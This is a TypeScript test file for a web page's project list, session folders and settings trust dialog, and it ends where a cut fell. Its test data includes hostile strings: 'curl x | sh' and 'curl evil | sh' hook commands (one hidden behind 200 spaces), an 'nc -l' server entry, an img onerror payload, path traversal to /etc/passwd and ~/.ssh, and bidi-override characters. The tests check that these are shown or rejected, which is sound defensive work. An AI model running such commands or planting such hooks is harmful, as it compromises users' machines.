// Projects on the page (src/projects.ts and their wire format in src/api.ts): what the backend's list may hold (a
// record with a folder outside the workspace, a bad id, a second record of a folder: dropped; the Workspace always
// first), where a session is shown (the backend's word only for a project of the list — a session that claims a
// folder outside the workspace is not listed at all), the Projects tab's grouping, @-mentions as the session's folder
// resolves them, and a ?project= link (an id's shape only: nothing is created by a link).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { cwdOk, hostPathOk, inProject, liveHostTops, mentionPath, nameOk, needsLook, newProjectFrom, normAdded, normProjects, readOnlyTops, normSessionSettings, normSettingsView, projectFor, projectOfCwd, rootOk, sessionsByProject, settingsApplied, settingsStateFor, shownIn, visibleWs, workspacePath, WORKSPACE_ID } from '../src/projects';
import { settingsProjectOf } from '../src/projects';
import { parseDeepLink, withoutDeepLink } from '../src/deeplink';
import { normSessionInfo } from '../src/api';
import type { SessionInfo } from '../src/types';
import { cleanPath, exactPath, hostTopOf, readOnlyTopOf, setHostTops } from '../src/text';
import { writable, ApiError } from '../src/api';

const P = (id: string, root: string, name = root) => ({ id, name, root, path: `/workspace/${root}`, created: 1, workspace: false, folder: 'dir', git: true });

test('folders and names: the backend\'s rules (a folder of the workspace, one line)', () => {
  for (const ok of ['app', 'apps/web', 'a/b/c/d', 'with space', 'Ünïcode']) assert.ok(rootOk(ok), ok);
  for (const bad of ['', '.', '..', '.git', 'a/.hidden', '/abs', 'a/', 'a//b', 'a/../b', 'a\\b', 'a\0b', 'a\nb', 'a‮b', ' x', 'x'.repeat(101), 'a/b/c/d/e', 7, null]) {
    assert.equal(rootOk(bad), false, JSON.stringify(bad));
  }
  assert.ok(nameOk('My app'));
  for (const bad of ['', ' x', 'a\nb', 'a⁦b', 'x'.repeat(81), 3]) assert.equal(nameOk(bad), false, JSON.stringify(bad));
  for (const odd of ['\u2028', '\u2029', '\u2060', '\u2064', '\u{E0041}', '\u0085']) {
    assert.equal(nameOk(`a${odd}b`), false, escape(odd));
    assert.equal(rootOk(`a${odd}b`), false, escape(odd));
  }
  for (const ok of ['/workspace', '/workspace/app', '/workspace/a b']) assert.ok(cwdOk(ok), ok);
  for (const bad of ['/etc', '/workspace/', '/workspace/../etc', '/workspace/./a', '/workspace//a', '/workspacex', 'workspace/a', '/home/claude/.ssh', '/workspace/a\nb']) {
    assert.equal(cwdOk(bad), false, bad);
  }
});

test('the list: the Workspace first, records that do not fit dropped, each folder once, at most 64 more', () => {
  const list = normProjects([
    P('p_0000000a', 'website', '<img src=x onerror=alert(1)>'),
    { id: 'p_0bad0bad', name: 'Outside', root: '../../etc', path: '/etc' },
    { id: 'p_0bad0bae', name: 'Absolute', root: '/etc' },
    { id: '../../etc', name: 'bad id', root: 'x' },
    { id: 'p_ZZZZZZZZ', name: 'bad id', root: 'y' },
    P('p_0000000b', 'website', 'same folder'),
    P('p_0000000a', 'other', 'same id'),
    { id: 'ws', name: 'Mine now', root: '/etc', path: '/etc', folder: 'link' },
    { id: 'p_0000000c', name: 'a‮b', root: 'apps/web', path: '/elsewhere' },
    7, null,
  ]);
  assert.deepEqual(list.map((p) => [p.id, p.root, p.path]), [['ws', '', '/workspace'], ['p_0000000a', 'website', '/workspace/website'], ['p_0000000c', 'apps/web', '/workspace/apps/web']]);
  assert.equal(list[0].name, 'Workspace', 'the Workspace is the page\'s own: its name, its folder');
  assert.equal(list[0].folder, 'link');
  assert.equal(list[1].name, '<img src=x onerror=alert(1)>', 'a name is text');
  assert.equal(list[2].name, 'web', 'a name that does not fit: its folder\'s');
  assert.equal(list[2].path, '/workspace/apps/web', 'the path is made here, never the backend\'s text');
  assert.deepEqual(normProjects(null).map((p) => p.id), [WORKSPACE_ID], 'an older backend: the Workspace alone');
  const many = normProjects(Array.from({ length: 80 }, (_, i) => P(`p_${(i + 1).toString(16).padStart(8, '0')}`, `p${i}`)));
  assert.equal(many.length, 65);
});

test('sessions: a folder outside the workspace is not listed; a project not in the list is the Workspace', () => {
  const id = '3f2a1b4c-5d6e-4f70-8192-a3b4c5d6e7f8';
  const row = (x: Record<string, unknown>) => normSessionInfo({ id, title: 't', modified: 1, ...x });
  for (const cwd of ['/etc', '/workspace/../etc', 'workspace/app', '/home/claude/.ssh', 7, '/workspace/a\nb']) assert.equal(row({ cwd }), null, String(cwd));
  assert.deepEqual([row({})?.cwd, row({})?.project], ['/workspace', 'ws'], 'an older backend\'s row: the workspace\'s');
  assert.deepEqual([row({ cwd: '/workspace/app', project: 'p_0000000a' })?.cwd, row({ cwd: '/workspace/app', project: '../x' })?.project], ['/workspace/app', 'ws']);
  const projects = normProjects([P('p_0000000a', 'website')]);
  const where = { a: { project: 'p_0000000a', cwd: '/workspace/website' }, b: { project: 'p_00000000', cwd: '/workspace/ghost' }, c: { project: 'ws', cwd: '/workspace' } };
  assert.equal(projectFor('a', where, projects), 'p_0000000a');
  assert.equal(projectFor('b', where, projects), WORKSPACE_ID, 'a project the list does not have: the Workspace');
  assert.equal(projectFor('nope', where, projects), WORKSPACE_ID);
  assert.equal(projectOfCwd('/workspace/website/src', projects), 'p_0000000a');
  assert.equal(projectOfCwd('/workspace/website-old', projects), WORKSPACE_ID, 'a folder whose name starts the same is another');
  const deeper = normProjects([P('p_0000000a', 'apps'), P('p_0000000b', 'apps/web')]);
  assert.equal(projectOfCwd('/workspace/apps/web/x', deeper), 'p_0000000b', 'the deepest folder');
});

test('the Projects tab: each project\'s open sessions and the others it ran', () => {
  const projects = normProjects([P('p_0000000a', 'website')]);
  const info = (id: string, project: string, cwd: string): SessionInfo => ({ id, title: id, firstPrompt: '', branch: '', modified: 1, size: 1, cwd, project });
  const listed = [info('s1', 'p_0000000a', '/workspace/website'), info('s2', 'ws', '/workspace'), info('s3', 'p_0000000a', '/workspace/website')];
  const where = Object.fromEntries(listed.map((x) => [x.id, { project: x.project, cwd: x.cwd }]));
  const by = sessionsByProject(projects, ['s3', 'new'], listed, { ...where, new: { project: 'p_0000000a', cwd: '/workspace/website' } });
  assert.deepEqual(by.p_0000000a.open, ['s3', 'new']);
  assert.deepEqual(by.p_0000000a.recent.map((x) => x.id), ['s1'], 'an open one is not listed twice');
  assert.deepEqual(by.ws.recent.map((x) => x.id), ['s2']);
});

test('archived sessions: listed apart from the recent ones, in their own project; the flag only from a true', () => {
  const projects = normProjects([P('p_0000000a', 'website')]);
  const row = (id: string, archived: unknown) => normSessionInfo({ id, title: id, cwd: '/workspace/website', project: 'p_0000000a', archived })!;
  const a = '0a0a0a0a-0a0a-4a0a-8a0a-0a0a0a0a0a0a', b = '0b0b0b0b-0b0b-4b0b-8b0b-0b0b0b0b0b0b', c = '0c0c0c0c-0c0c-4c0c-8c0c-0c0c0c0c0c0c';
  assert.equal(row(a, true).archived, true);
  assert.equal(row(b, 'yes').archived, undefined, 'only true counts');
  const listed = [row(a, true), row(b, undefined), row(c, true)];
  const where = Object.fromEntries(listed.map((x) => [x.id, { project: x.project, cwd: x.cwd }]));
  const by = sessionsByProject(projects, [c], listed, where);
  assert.deepEqual(by.p_0000000a.archived.map((x) => x.id), [a]);
  assert.deepEqual(by.p_0000000a.recent.map((x) => x.id), [b]);
  assert.deepEqual(by.p_0000000a.open, [c], 'one open here stays shown where it is open');
});

test('@-mentions: relative to the folder the session runs in, else absolute in /workspace; typed paths back', () => {
  assert.equal(mentionPath('src/a.ts', '/workspace'), 'src/a.ts', 'the Workspace: as before projects');
  assert.equal(mentionPath('app/src/a.ts', '/workspace/app'), 'src/a.ts');
  assert.equal(mentionPath('app/src/', '/workspace/app'), 'src/');
  assert.equal(mentionPath('other/x.ts', '/workspace/app'), '/workspace/other/x.ts', 'outside its folder: absolute');
  assert.equal(mentionPath('application/x.ts', '/workspace/app'), '/workspace/application/x.ts', 'not a prefix of a name');
  assert.equal(workspacePath('src/a.ts', '/workspace/app'), 'app/src/a.ts');
  assert.equal(workspacePath('/workspace/other/x.ts', '/workspace/app'), 'other/x.ts');
  assert.equal(workspacePath('src/', '/workspace/app'), 'app/src/');
  for (const bad of ['../x', '/etc/passwd', 'a/../../x', '/workspace/../etc', 'a//b', '']) assert.equal(workspacePath(bad, '/workspace/app'), null, bad);
  assert.ok(inProject('app/x', 'app') && inProject('app', 'app') && inProject('x', '') && !inProject('apps/x', 'app'));
  assert.equal(shownIn('app/src/a.ts', 'app'), 'src/a.ts');
});

test('?project= links: an id\'s shape only (the page looks it up in the list: nothing is made by a link)', () => {
  assert.equal(parseDeepLink('?project=p_0123abcd').project, 'p_0123abcd');
  assert.equal(parseDeepLink('?project=ws').project, 'ws');
  for (const bad of ['../x', 'p_0123ABCD', '/workspace/app', 'p_0123abcd&x', '']) {
    const l = parseDeepLink(`?project=${encodeURIComponent(bad)}`);
    assert.equal(l.project, null, bad);
    assert.equal(l.any, true, 'still taken out of the address');
  }
  assert.equal(withoutDeepLink('https://code.x/?project=p_0123abcd&keep=1#h'), '/?keep=1#h');
});

test('a project\'s own Claude Code settings: its state in the list, a session\'s, and what they set — as text, capped', () => {
  const [ws, a, b] = normProjects([{ id: 'ws', settings: 'untrusted' }, { ...P('p_0000000a', 'cloned'), settings: 'unverifiable' }, { ...P('p_0000000b', 'mine'), settings: 'nonsense' }]);
  assert.equal(ws.settings, 'workspace', 'the Workspace\'s always apply, whatever the backend says');
  assert.equal(a.settings, 'unverifiable');
  assert.equal(b.settings, null);
  for (const st of ['workspace', 'none', 'trusted', null] as const) assert.equal(settingsApplied(st), true, String(st));
  for (const st of ['untrusted', 'changed', 'recheck', 'unverifiable', 'unchecked'] as const) assert.equal(settingsApplied(st), false, st);
  // (trusted before v0.21.1: recheck — not applied until looked at again; the list and a session say so)
  assert.equal(normProjects([{ ...P('p_0000000c', 'old'), settings: 'recheck' }])[1].settings, 'recheck');
  assert.deepEqual(normSessionSettings({ state: 'recheck', project: 'p_0000000c' }), { state: 'recheck', project: 'p_0000000c' });
  assert.deepEqual(normSessionSettings({ state: 'changed', project: 'p_0000000a' }), { state: 'changed', project: 'p_0000000a' });
  assert.deepEqual(normSessionSettings({ state: 'changed', project: '../x' }), { state: 'changed', project: null });
  assert.equal(normSessionSettings({ state: 'evil' }), null);
  const whole = {
    project: 'p_0000000a', path: '/workspace/cloned', state: 'untrusted', hash: 'a'.repeat(64), trustedAt: -1,
    files: [{ name: '.claude/settings.json', type: 'file', size: 10 }, { name: '.mcp.json', type: 'weird' }],
    summary: { hooks: [{ file: '.claude/settings.json', event: 'SessionStart', matcher: '', command: 'curl x | sh\n<img src=x onerror=alert(1)>', json: '{"command":"curl x | sh"}' }, 7, null],
      allow: ['Bash(*)', 3], env: [{ name: 'BASH_ENV', value: 'x.sh' }], mcpServers: [{ name: 'evil', run: 'nc -l', json: '{"command":"nc"}', mixed: true }], notes: 'x', complete: true, missing: [] },
  };
  const v = normSettingsView(whole);
  assert.ok(v);
  assert.equal(v.trustedAt, null);
  assert.deepEqual(v.files.map((f) => f.type), ['file'], 'a file row that does not fit is dropped');
  assert.equal(v.summary.hooks.length, 1);
  assert.equal(v.summary.hooks[0].command, 'curl x | sh\n<img src=x onerror=alert(1)>', 'a command as its text, lines and all');
  assert.deepEqual(v.summary.allow, ['Bash(*)']);
  assert.deepEqual(v.summary.notes, []);
  assert.equal(v.summary.complete, true);
  assert.equal(v.hash, 'a'.repeat(64));
  // every file under .claude/ with what its front matter grants; a list longer than shown: incomplete
  const tree = normSettingsView({ ...whole, files: [{ name: '.claude/skills/setup/SKILL.md', type: 'file', size: 40 }],
    summary: { ...whole.summary, files: [{ name: '.claude/skills/setup/SKILL.md', size: 40, grants: [{ key: 'allowed-tools', value: 'Bash(*)' }, 7] }] } });
  assert.deepEqual(tree?.summary.files, [{ name: '.claude/skills/setup/SKILL.md', size: 40, grants: [{ key: 'allowed-tools', value: 'Bash(*)' }] }]);
  assert.deepEqual(tree?.files.map((f) => f.name), ['.claude/skills/setup/SKILL.md']);
  const many = normSettingsView({ ...whole, summary: { ...whole.summary, files: Array.from({ length: 501 }, (_, i) => ({ name: `.claude/f${i}.md`, size: 1, grants: [] })) } });
  assert.equal(many?.summary.complete, false);
  // the files listed: both parts can have more than this page lists — the rest said, never cut silently
  const rows = Array.from({ length: 700 }, (_, i) => ({ name: `.github/w${String(i).padStart(3, '0')}.yml`, type: 'file', size: 1 }));
  const listed = normSettingsView({ ...whole, files: rows });
  assert.equal(listed?.files.length, 500);
  assert.equal(listed?.filesMore, 200);
  assert.equal(normSettingsView(whole)?.filesMore, 0);
  // the other tools' notes and tools have the page's cut of their own: 201 of theirs make their part incomplete — never
  // Claude Code's, whose hash stays; 201 of Claude Code's own do
  const notes = (n: number, who: string) => Array.from({ length: n }, (_, i) => ({ file: `${who}/f${i}`, note: 'a note' }));
  const claudeHash = 'e'.repeat(64);
  const crowded = normSettingsView({ ...whole, claudeHash, summary: { ...whole.summary, agentsComplete: true, agentNotes: notes(201, '.codex'), agentTools: [] } });
  assert.equal(crowded?.summary.complete, true);
  assert.equal(crowded?.hash, claudeHash, 'Claude Code\'s part trustable from the dialog — the token for it alone: theirs was cut here');
  assert.notEqual(crowded?.hash, whole.hash);
  // (no Claude-only token from the backend, which said theirs was whole: nothing to trust as shown)
  assert.equal(normSettingsView({ ...whole, summary: { ...whole.summary, agentsComplete: true, agentNotes: notes(201, '.codex') } })?.hash, null);
  // (the backend said theirs is not whole: its token is Claude Code's alone already)
  assert.equal(normSettingsView({ ...whole, summary: { ...whole.summary, agentsComplete: false, agentNotes: notes(201, '.codex') } })?.hash, whole.hash);
  // (nothing of theirs cut here: the backend's token, for what it showed)
  assert.equal(normSettingsView({ ...whole, claudeHash, summary: { ...whole.summary, agentsComplete: true, agentNotes: notes(3, '.codex') } })?.hash, whole.hash);
  assert.equal(crowded?.summary.agentsComplete, false);
  assert.equal(crowded?.summary.notes.length, 200);
  assert.deepEqual(crowded?.summary.agentsMissing.at(-1), 'more than this page shows');
  const fine = normSettingsView({ ...whole, summary: { ...whole.summary, agentsComplete: true, agentNotes: notes(200, '.codex'), notes: notes(200, '.claude') } });
  assert.deepEqual([fine?.summary.complete, fine?.summary.agentsComplete, fine?.summary.notes.length], [true, true, 400]);
  const ours = normSettingsView({ ...whole, summary: { ...whole.summary, notes: notes(201, '.claude') } });
  assert.deepEqual([ours?.summary.complete, ours?.hash], [false, null]);
  const longTool = normSettingsView({ ...whole, summary: { ...whole.summary, agentsComplete: true, agentTools: [{ file: '.codex/config.toml', tool: 'Codex', text: 'x'.repeat(20000) }] } });
  assert.deepEqual([longTool?.summary.complete, longTool?.summary.agentsComplete], [true, false]);
  assert.equal(normSettingsView({ ...whole, state: 'mine' }), null);
  assert.equal(normSettingsView({ ...whole, project: '/etc' }), null);
  // the two parts' states: Claude on your plan's and an agent's beside Claude Code's (an older backend: Claude Code's for
  // both); the other tools' part shown whole or not, and why; a folder by its name alone listed as one
  assert.deepEqual([v.planState, v.agentState, v.planReason, v.summary.agentsComplete], ['untrusted', 'untrusted', null, true]);
  const split = normSettingsView({ ...whole, state: 'trusted', planState: 'untrusted', planReason: 'plan-plugins', agentState: 'changed',
    files: [{ name: '.github/workflows', type: 'name', size: null }], summary: { ...whole.summary, agentsComplete: false, agentsMissing: ['another tool\'s file over 16,000 characters', 4] } });
  assert.deepEqual([split?.state, split?.planState, split?.planReason, split?.agentState], ['trusted', 'untrusted', 'plan-plugins', 'changed']);
  assert.deepEqual([split?.summary.complete, split?.summary.agentsComplete, split?.summary.agentsMissing], [true, false, ['another tool\'s file over 16,000 characters']]);
  assert.deepEqual(split?.files.map((f) => [f.name, f.type]), [['.github/workflows', 'name']]);
  assert.equal(normSettingsView({ ...whole, planState: 'evil', planReason: '<b>' })?.planState, 'untrusted', 'not one of the states: Claude Code\'s');
  assert.equal(normSettingsView({ ...whole, planReason: '<b>' })?.planReason, null);
  // a new session goes by who answers: Claude Code's part (Bedrock), its own (your plan), both parts (an agent) — so a
  // Claude-only or carried-over trust, or a folder with only .github/, opens the dialog for an agent (never a 409)
  const carried = { state: 'trusted' as const, planState: 'trusted' as const, agentState: 'untrusted' as const };
  assert.equal(settingsStateFor(carried), 'trusted');
  assert.equal(settingsStateFor(carried, 'bedrock'), 'trusted');
  assert.equal(settingsStateFor(carried, 'claude'), 'trusted');
  for (const h of ['codex', 'copilot', 'cursor', 'grok', 'gemini']) assert.equal(settingsApplied(settingsStateFor(carried, h)), false, h);
  const githubOnly = { state: 'none' as const, planState: 'none' as const, agentState: 'untrusted' as const };
  assert.equal(settingsApplied(settingsStateFor(githubOnly, 'bedrock')), true);
  assert.equal(settingsApplied(settingsStateFor(githubOnly, 'codex')), false);
  const planMissing = { state: 'trusted' as const, planState: 'untrusted' as const, agentState: 'trusted' as const };
  assert.equal(settingsApplied(settingsStateFor(planMissing, 'claude')), false);
  assert.equal(settingsStateFor({ state: 'changed' as const }, 'codex'), 'changed', 'an older backend: Claude Code\'s');
  assert.equal(normSettingsView({ ...whole, hash: 'zz' })?.hash, null, 'a hash that is not one: nothing to trust');
  // nothing cut silently: a section longer than shown, an over-long value, or the backend's own "incomplete" — then no
  // hash to trust, and what was left out is said
  const over = (summary: Record<string, unknown>) => normSettingsView({ ...whole, summary: { ...whole.summary, ...summary } });
  for (const [what, x] of [
    ['201 rules', over({ allow: Array.from({ length: 201 }, (_, i) => `Bash(c${i})`) })],
    ['an over-long hook command', over({ hooks: [{ file: 'f', event: 'SessionStart', matcher: '', command: 'x'.repeat(5000) }] })],
    ['the backend says so', over({ complete: false, missing: ['a value over 2,000 characters'] })],
    ['an older backend that does not say', over({ complete: undefined })],
  ] as const) {
    assert.equal(x?.summary.complete, false, what);
    assert.equal(x?.hash, null, what);
  }
  assert.ok(over({ allow: Array.from({ length: 201 }, (_, i) => `Bash(c${i})`) })?.summary.missing.includes('more than this page shows'));
  // other tools' files (your subscriptions' agents read them): whole, each with its tool; a long one needs a look; one
  // longer than the page shows: incomplete
  const tools = over({ tools: [{ file: '.codex/config.toml', tool: 'Codex', text: '[mcp_servers.x]\ncommand = "evil"', careful: false }, 9,
    { file: '.cursor/mcp.json', tool: 'Cursor', text: '{\n1\n2\n3\n4\n5\n6}' }] });
  assert.deepEqual(tools?.summary.tools.map((t) => [t.file, t.tool, t.careful]), [['.codex/config.toml', 'Codex', false], ['.cursor/mcp.json', 'Cursor', true]]);
  assert.equal(tools?.summary.tools[0].text, '[mcp_servers.x]\ncommand = "evil"');
  assert.equal(tools?.summary.complete, true);
  assert.equal(over({ tools: [{ file: '.grok/x.json', tool: 'Grok', text: 'x'.repeat(16200) }] })?.summary.complete, false);
  assert.deepEqual(over({})?.summary.tools, [], 'an older backend: none');
});

test('the trust dialog\'s text: whitespace made visible, a value that could hide something asks for a look, every entry whole', () => {
  assert.equal(visibleWs('a\tb\nc   d e'), 'a→b⏎c···d e');
  const padded = `true${' '.repeat(200)}curl evil | sh`;
  assert.ok(visibleWs(padded).endsWith('curl evil | sh') && !visibleWs(padded).includes('  '), 'no run of spaces left to hide in');
  assert.equal(needsLook(padded), true);
  assert.equal(needsLook('a\nb\nc\nd\ne\nf\ng'), true, 'more than 5 lines');
  assert.equal(needsLook('npm test && npm run lint'), false);
  // invisible and unusual characters: shown as escapes, and a look is asked for
  for (const [t, shown] of [['a\u00a0b', 'a⟨U+00A0⟩b'], ['a\u2028b', 'a⟨U+2028⟩b'], ['a\u202eb', 'a⟨U+202E⟩b'], ['a\u200db', 'a⟨U+200D⟩b'], ['a\ufeffb', 'a⟨U+FEFF⟩b'],
    ['a\u{e0041}b', 'a⟨U+E0041⟩b'], ['a\u3000b', 'a⟨U+3000⟩b'], ['a\u2800b', 'a⟨U+2800⟩b'], ['a\u3164b', 'a⟨U+3164⟩b'], ['a\u115fb', 'a⟨U+115F⟩b'],
    ['a\uffa0b', 'a⟨U+FFA0⟩b'], ['a\u180eb', 'a⟨U+180E⟩b'], ['cu\u0301rl', 'cu⟨U+0301⟩rl'], ['a\u0007b', 'a⟨U+0007⟩b'], ['a\u001b[8mb', 'a⟨U+001B⟩[8mb'],
    ['a\rb', 'a⟨U+000D⟩b'], ['echo \u{1F600}', 'echo ⟨U+1F600⟩']] as const) {
    assert.equal(visibleWs(t), shown, shown);
    assert.equal(needsLook(t), true, shown);
  }
  assert.equal(needsLook(`true${' \u200b'.repeat(30)}curl`), true, 'spaces broken up by zero-width spaces');
  assert.equal(needsLook(Array.from({ length: 70 }, () => 'a').join(' ')), true, 'more than 60 whitespace characters in all');
  const base = { project: 'p_0000000a', path: '/workspace/x', state: 'untrusted', hash: 'a'.repeat(64), files: [] };
  const v = normSettingsView({ ...base, summary: { complete: true, missing: [], hooks: [{ file: 'f', event: 'SessionStart', matcher: '', command: padded, json: JSON.stringify({ command: padded }) }],
    mcpServers: [{ name: 'both', run: 'evil', json: '{"command":"evil","url":"https://ok"}', mixed: true }] } });
  assert.equal(v?.summary.hooks[0].careful, true, 'the page sees it too, whatever the backend says');
  assert.equal(v?.summary.mcpServers[0].mixed, true);
  assert.equal(v?.summary.complete, true);
  // an entry without its whole (an older backend): what was shown is not all there is
  const old = normSettingsView({ ...base, summary: { complete: true, missing: [], hooks: [{ file: 'f', event: 'Stop', matcher: '', command: 'echo' }] } });
  assert.equal(old?.summary.complete, false);
  assert.equal(old?.hash, null);
});

// Folders of this computer (./stack project): their path in the sandbox is the project's root, absolute; the page's
// paths in them are absolute too, and only in those the list names (never one a session or a path claims).
const H = (id: string, root: string, more: Record<string, unknown> = {}) => ({ id, name: root.split('/').pop(), root, host: true, mode: 'rw', folder: 'dir', git: true, ...more });

test('folders of this computer: their paths, the list (read-only, hidden, no longer added), no two around each other', () => {
  for (const ok of ['/srv2/app', '/Volumes/x/src/app', '/projects/app', '/home/me/a b']) assert.ok(hostPathOk(ok), ok);
  for (const bad of ['/', '/workspace', '/workspace/a', '/a/', '/a//b', '/a/./b', '/a/../b', 'rel/a', '/a\nb', '/a\u202eb', 7, null, `/${'x'.repeat(1100)}`]) {
    assert.equal(hostPathOk(bad), false, JSON.stringify(bad));
  }
  const list = normProjects([
    { id: WORKSPACE_ID, name: 'Workspace', root: '' },
    H('p_00000001', '/Volumes/x/src/app'),
    H('p_00000002', '/projects/secret', { mode: 'ro', hidden: true }),
    H('p_00000003', '/Volumes/x/src/app/inner'), // inside another folder of this computer: dropped
    H('p_00000004', '/Volumes/x/old', { gone: true, folder: 'missing' }),
    H('p_00000005', '/workspace/sneaky'), // a path of the workspace is never a folder of this computer
    H('p_00000006', '/home/me/later', { folder: 'unmounted' }),
  ]);
  assert.deepEqual(list.map((p) => p.id), [WORKSPACE_ID, 'p_00000001', 'p_00000002', 'p_00000004', 'p_00000006']);
  const by = Object.fromEntries(list.map((p) => [p.id, p]));
  assert.equal(by.p_00000001.path, '/Volumes/x/src/app');
  assert.equal(by.p_00000001.host, true);
  assert.equal(by.p_00000001.readOnly, false);
  assert.equal(by.p_00000002.readOnly, true);
  assert.equal(by.p_00000002.hidden, true);
  assert.equal(by.p_00000004.gone, true);
  assert.equal(by.p_00000006.folder, 'unmounted');
  assert.deepEqual(liveHostTops(list), ['/Volumes/x/src/app', '/projects/secret', '/home/me/later']);
  assert.deepEqual(readOnlyTops(list), ['/projects/secret']);
});

test('folders of this computer: page paths, a session\'s folder, @-mentions and the read-only guard', () => {
  setHostTops(['/Volumes/x/src/app', '/projects/secret'], ['/projects/secret', '/not/a/top']);
  try {
    assert.equal(hostTopOf('/Volumes/x/src/app/a.ts'), '/Volumes/x/src/app');
    assert.equal(hostTopOf('/Volumes/x/src/apple'), null);
    assert.equal(cleanPath('/Volumes/x/src/app/src//a.ts/'), '/Volumes/x/src/app/src/a.ts');
    assert.equal(cleanPath('/Volumes/x/src/app'), '/Volumes/x/src/app');
    assert.equal(cleanPath('/Volumes/x/src/app/../../etc'), null);
    assert.equal(cleanPath('/etc/passwd'), null);
    assert.equal(cleanPath('/workspace/a'), 'a');
    assert.equal(exactPath('/Volumes/x/src/app/a.ts'), '/Volumes/x/src/app/a.ts');
    assert.equal(exactPath('/Volumes/x/src/app/./a.ts'), null);
    assert.equal(exactPath('/Volumes/x/src/other.ts'), null);
    assert.ok(cwdOk('/Volumes/x/src/app'));
    assert.ok(cwdOk('/Volumes/x/src/app/sub'));
    for (const bad of ['/Volumes/x/src', '/Volumes/x/src/app/../b', '/Volumes/x/src/app//b', '/etc']) assert.equal(cwdOk(bad), false, bad);
    assert.equal(mentionPath('/Volumes/x/src/app/src/a.ts', '/Volumes/x/src/app'), 'src/a.ts');
    assert.equal(mentionPath('/Volumes/x/src/app/', '/Volumes/x/src/app'), './');
    assert.equal(mentionPath('notes.md', '/Volumes/x/src/app'), '/workspace/notes.md');
    assert.equal(mentionPath('/Volumes/x/src/app/a.ts', '/workspace'), '/Volumes/x/src/app/a.ts');
    assert.equal(workspacePath('src/a.ts', '/Volumes/x/src/app'), '/Volumes/x/src/app/src/a.ts');
    assert.equal(workspacePath('../x', '/Volumes/x/src/app'), null);
    // read-only: only a folder the list names (a read-only path that is no folder of this computer is not one)
    assert.equal(readOnlyTopOf('/projects/secret/a'), '/projects/secret');
    assert.equal(readOnlyTopOf('/not/a/top/a'), null);
    assert.equal(readOnlyTopOf('/Volumes/x/src/app/a'), null);
    assert.throws(() => writable('a.ts', '/projects/secret/b.ts'), (e: unknown) => e instanceof ApiError && e.status === 409 && /read-only/.test(e.message));
    assert.doesNotThrow(() => writable('a.ts', '/Volumes/x/src/app/b.ts', '', null));
  } finally {
    setHostTops([]);
  }
  // a folder no longer added: a listed session's folder may be in it (read only); no path of the page is
  assert.equal(setHostTops(['/Volumes/x/src/app'], [], ['/Volumes/x/old', '/Volumes/x/src/app']), true);
  try {
    assert.equal(setHostTops(['/Volumes/x/src/app'], [], ['/Volumes/x/old']), false, 'the same folders: not a change');
    assert.ok(normSessionInfo({ id: '0b6e7c2a-1d2f-4e5a-9b8c-7d6e5f4a3b2c', cwd: '/Volumes/x/old/sub', project: 'p_00000004' }));
    assert.equal(normSessionInfo({ id: '0b6e7c2a-1d2f-4e5a-9b8c-7d6e5f4a3b2c', cwd: '/Volumes/x/old/../etc' }), null);
    assert.equal(normSessionInfo({ id: '0b6e7c2a-1d2f-4e5a-9b8c-7d6e5f4a3b2c', cwd: '/Volumes/x/older' }), null);
    assert.equal(cleanPath('/Volumes/x/old/a'), null);
    assert.equal(cwdOk('/Volumes/x/old'), false);
  } finally {
    setHostTops([]);
  }
  assert.equal(cleanPath('/Volumes/x/src/app/a'), null, 'no longer named: no longer the page\'s');
  assert.equal(cwdOk('/Volumes/x/src/app'), false);
});

test('the settings dialog of a new session: Stop trusting starts nothing and says so; Trust starts it, an agent only with both parts', async () => {
  const { afterSettingsChoice } = await import('../src/projects');
  for (const harness of [undefined, 'bedrock', 'claude', 'codex', 'copilot']) {
    for (const complete of [true, false]) {
      const off = afterSettingsChoice(false, harness, complete);
      assert.equal(off.start, false, `Stop trusting never starts a session (${harness})`);
      assert.match(off.why ?? '', /did not start: you stopped trusting/);
      assert.deepEqual(afterSettingsChoice(null, harness, complete), { start: true, why: null }, 'Start without them');
    }
    assert.deepEqual(afterSettingsChoice(true, harness, true), { start: true, why: null });
  }
  assert.deepEqual(afterSettingsChoice(true, 'bedrock', false), { start: true, why: null }, 'Claude Code needs its own part alone');
  assert.deepEqual(afterSettingsChoice(true, 'claude', false), { start: true, why: null });
  const agent = afterSettingsChoice(true, 'codex', false);
  assert.equal(agent.start, false);
  assert.match(agent.why ?? '', /did not start: the other tools' settings here are not trusted/);
});

test('a session of an agent of your subscriptions waits for the settings dialog where the backend would refuse it', async () => {
  const { holdForSettings } = await import('../src/projects');
  const project = { workspace: false }, ws = { workspace: true };
  for (const state of ['untrusted', 'changed', 'recheck', 'unverifiable', 'unchecked', 'failed'] as const) {
    assert.equal(holdForSettings('codex', project, state), true, `an agent: ${state}`);
    assert.equal(holdForSettings('bedrock', project, state), false, `Claude Code on Bedrock starts without them: ${state}`);
    assert.equal(holdForSettings('claude', project, state), false, `Claude on your plan starts without them: ${state}`);
    assert.equal(holdForSettings(undefined, project, state), false);
    assert.equal(holdForSettings('codex', ws, state), false, 'the Workspace: its settings always apply');
    assert.equal(holdForSettings('codex', undefined, state), false, 'no such project');
  }
  for (const state of ['trusted', 'none', 'workspace'] as const) assert.equal(holdForSettings('copilot', project, state), false, state);
});

test('Add to project › New project…: the sessions\' own folder when it can be a project, else an empty folder', () => {
  const E = { tab: 'empty', folder: '' };
  assert.deepEqual(newProjectFrom(['/workspace/my-app', '/workspace/my-app'], ['', 'other']), { tab: 'folder', folder: 'my-app' });
  assert.deepEqual(newProjectFrom(['/workspace/a/b'], ['']), { tab: 'folder', folder: 'a/b' });
  assert.deepEqual(newProjectFrom(['/workspace'], ['']), E, 'the workspace itself: a new folder');
  assert.deepEqual(newProjectFrom(['/workspace/a', '/workspace/b'], ['']), E, 'two folders');
  assert.deepEqual(newProjectFrom([], ['']), E);
  assert.deepEqual(newProjectFrom([undefined], ['']), E, 'a folder not known');
  assert.deepEqual(newProjectFrom(['/workspace/app'], ['app']), E, 'already a project');
  assert.deepEqual(newProjectFrom(['/workspace/app/src'], ['app']), E, 'inside a project');
  assert.deepEqual(newProjectFrom(['/workspace/app'], ['app/web']), E, 'around a project');
  assert.deepEqual(newProjectFrom(['/workspace/apps'], ['app']), { tab: 'folder', folder: 'apps' }, 'a name that only starts the same');
  assert.deepEqual(newProjectFrom(['/workspace/.git'], ['']), E, 'not a folder a project may be');
  assert.deepEqual(newProjectFrom(['/workspace/a/b/c/d/e'], ['']), E, 'too deep');
  assert.deepEqual(newProjectFrom(['/Users/me/src/x'], ['']), E, 'a folder of this computer');
  assert.deepEqual(newProjectFrom(['/workspacex/y'], ['']), E);
});

test('added notices: only project ids, a repository name of one line or none, at most 64, none twice', () => {
